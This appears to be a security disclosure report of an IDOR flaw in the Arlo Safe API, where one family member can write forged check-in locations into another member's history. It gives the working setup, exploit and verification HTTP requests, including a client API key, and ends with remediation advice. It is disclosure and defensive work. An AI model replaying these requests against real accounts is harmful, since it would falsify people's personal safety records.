# [Med] Broken Access Control / IDOR: family-scoped authorization on the Arlo Safe check-in write lets a plain member forge another member's check-in and inject arbitrary location data into the victim's location history

## Description

Insecure Direct Object Reference (IDOR) occurs when there are no access control checks to verify if a request to interact with a resource is valid. An IDOR vulnerability within this application allows an attacker to view/modify Personally Identifiable Information (PII) by iterating through object identifiers.

On the Arlo Safe service (`https://myapi.arlo.com`), the check-in write endpoint `POST /arlosafe/checkin/user/{userId}/locations` takes the victim's identity directly from the `{userId}` path parameter and enforces its authorization at FAMILY scope instead of SELF scope: the server only verifies that the caller shares a family with the `{userId}` target, not that the target is the caller. A plain family member (`isAdmin:false`) can therefore write attacker-chosen check-in data (latitude, longitude, address label, battery level) into another member's personal safety record. A per-user check does exist - the identical request against a userId outside the family is rejected `403 {"code":"2001"}` - but it is deliberately waived for fellow family members, although the shipped Arlo Safe client only ever performs self-targeted check-ins (`CheckInUseCase$Params` carries no userId parameter).

Preconditions for exploitation (setup, not part of the defect): the attacker needs a valid Arlo access token and needs to be a member of a family containing the victim. Both are reachable by an unauthenticated outsider through a second confirmed defect - family invitations are keyed to an unverified, self-asserted phone number (no SMS verification) and the invite objects disclose the victim's `familyId` - so in practice any account can position itself inside an arbitrary victim family and then exploit this IDOR. Steps 1-3 below cover this one-time setup.

## Business Impact

IDOR can lead to reputational damage for the business through the impact to customers' trust. The severity of the impact to the business is dependent on the sensitivity of the data being stored in, and transmitted by the application.

Arlo Safe is sold as a personal-safety product: check-ins ("I am safe / I am here") are safety signals displayed to the victim and to every family member. This vulnerability lets a member silently fabricate the victim's safety signal - planting false "I am safe at <location>" records into the victim's history - which the victim's own app and the rest of the family then display as genuine. The forged records are permanent: no API exists to delete or correct them (`/arlosafe/checkin/.../locations` has no `DELETE` route). Combined with the unverified-phone invite defect above, an outsider can forge the safety check-in of an arbitrary victim with no prior relationship.

## Steps to Reproduce

1. Use a browser with Burp Proxy (or an HTTP client) and two accounts you own: **User Account A** = `N7TS9S-342-173113662` (family owner, the victim) and **User Account B** = `85SVB-342-173204123` (the attacker). Mint a bearer token for each account (used in every request below, together with `Auth-Version: 2` and `X-DreamFactory-Api-Key`, the client app key embedded in the public Arlo Safe APK):

```
POST /ocapi/accounts/v1/auth HTTP/1.1
Host: myapi-web.arlo.com
Content-Type: application/json

{"email":"<account email>","password":"<base64(password)>"}
```

2. One-time setup - as **User Account A**, invite B's phone into A's family, and as **User Account B**, accept the invitation:

```
PUT /arlosafe/families/FML_N7TS9S-342-173113662_0de910bc-2480-48d9-9f0e-deaf45cd1a5b/members HTTP/1.1
{"firstName":"Jwt","lastName":"Probe","phoneNumber":"15555550107","isAdmin":false,"trackingMode":"live"}     -> 200

PUT /arlosafe/families/FML_N7TS9S-342-173113662_0de910bc-2480-48d9-9f0e-deaf45cd1a5b/invites/15555550107     -> 200
```

3. Exploit - as **User Account B** (plain member), send the check-in write with **User Account A's** `userId` in the path and attacker-chosen location values. The request is accepted `200 {"success":true}`:

```
POST /arlosafe/checkin/user/N7TS9S-342-173113662/locations HTTP/1.1
Host: myapi.arlo.com
Authorization: <User Account B AccessTokenV2 - NOT the victim's token>
Auth-Version: 2
X-DreamFactory-Api-Key: 891f1464a097626a5e237d2344b176ce60c191e141691d298401eb7941f2b0c7
Content-Type: application/json
Accept: application/json

{"uuid":"11111111-8247-4a4a-8b8b-824700000001","type":"manual","latitude":40.7003,"longitude":-75.7003,"address":"v1118checkin-onbehalf","batteryLevel":55}
```

{{screenshot}}

4. Impact - as **User Account A** (the victim), read A's own location history. The attacker-chosen values now appear as the newest entry of the victim's record:

```
GET /arlosafe/checkin/families/FML_N7TS9S-342-173113662_0de910bc-2480-48d9-9f0e-deaf45cd1a5b/members/N7TS9S-342-173113662/locations HTTP/1.1
Host: myapi.arlo.com
```

```json
{"data":{"items":[{"timestamp":1794938116620,"latitude":40.7003,"longitude":-75.7003,"type":"manual","address":"v1118checkin-onbehalf","uuid":"11111111-8247-4a4a-8b8b-824700000001"}]},"success":true}
```

{{screenshot}}

5. Control (proves intent) - the same request from the same attacker B against a userId that is NOT a family member is rejected, so the per-user check exists and is only bypassed for family members:

```
POST /arlosafe/checkin/user/MRZJY9-342-173201303/locations   ->   403 {"code":"2001","message":"Not authorized to perform this action for another user"}
```

{{screenshot}}

## Proof of Concept (PoC)

A malicious attacker could leverage this IDOR vulnerability to modify the victim's PII by using the following payload - the `{userId}` path parameter is the object reference: it is fully attacker-controlled, and the server attributes the resulting check-in record to that userId using only the attacker's own token:

``` bash
POST /arlosafe/checkin/user/N7TS9S-342-173113662/locations HTTP/1.1
Host: myapi.arlo.com
Authorization: <User Account B AccessTokenV2 - NOT the victim's token>
Auth-Version: 2
X-DreamFactory-Api-Key: 891f1464a097626a5e237d2344b176ce60c191e141691d298401eb7941f2b0c7
Content-Type: application/json
Accept: application/json

{"uuid":"11111111-8247-4a4a-8b8b-824700000001","type":"manual","latitude":40.7003,"longitude":-75.7003,"address":"v1118checkin-onbehalf","batteryLevel":55}
```

The server accepts the write with the attacker's token and attributes the record to the victim:

``` http
HTTP/1.1 200 OK
Content-Type: application/json;charset=UTF-8

{"success":true}
```

Below is a screenshot demonstrating the exposed object executing (the exploit request and its `200` response):

{{screenshot}}

The victim's own authenticated read then returns the forged entry inside the victim's location history - proof that the attacker-chosen values were really written into the victim's object:

``` http
GET /arlosafe/checkin/families/FML_N7TS9S-342-173113662_0de910bc-2480-48d9-9f0e-deaf45cd1a5b/members/N7TS9S-342-173113662/locations HTTP/1.1
Host: myapi.arlo.com
Authorization: <User Account A (victim) AccessTokenV2>

HTTP/1.1 200 OK

{"data":{"items":[{"timestamp":1794938116620,"latitude":40.7003,"longitude":-75.7003,"type":"manual","address":"v1118checkin-onbehalf","uuid":"11111111-8247-4a4a-8b8b-824700000001"}]},"success":true}
```

The following screenshot(s) demonstrate(s) this additional impact:

{{screenshot}}

- The forged "I am safe at <location>" record is displayed to the victim and every family member as a genuine safety signal, and it cannot be deleted or corrected (no `DELETE` route on `/arlosafe/checkin/.../locations`).

## Remediation

- Enforce SELF scope on `POST /arlosafe/checkin/user/{userId}/locations`: derive the subject from the authenticated token/session and reject any `{userId}` that differs from the caller with `403` (reuse the existing per-user check that already returns `code 2001` for non-members - only the family-member exemption needs to be removed).
- If on-behalf check-ins are an intended product feature, make it explicit and least-privileged: require an owner/admin role plus the target member's consent, store `authorUserId` alongside `subjectUserId`, and surface the author in the UI so a forged check-in is distinguishable from a genuine one.
- Add server-side negative regression tests for every route carrying a `{userId}` path parameter: a family member writing to another member's object must receive `403`, not `200`.
- Provide the subject or owner a way to delete or flag check-in/location-history records, so injected entries can be remediated, and log/alert on cross-member check-in writes for abuse detection.
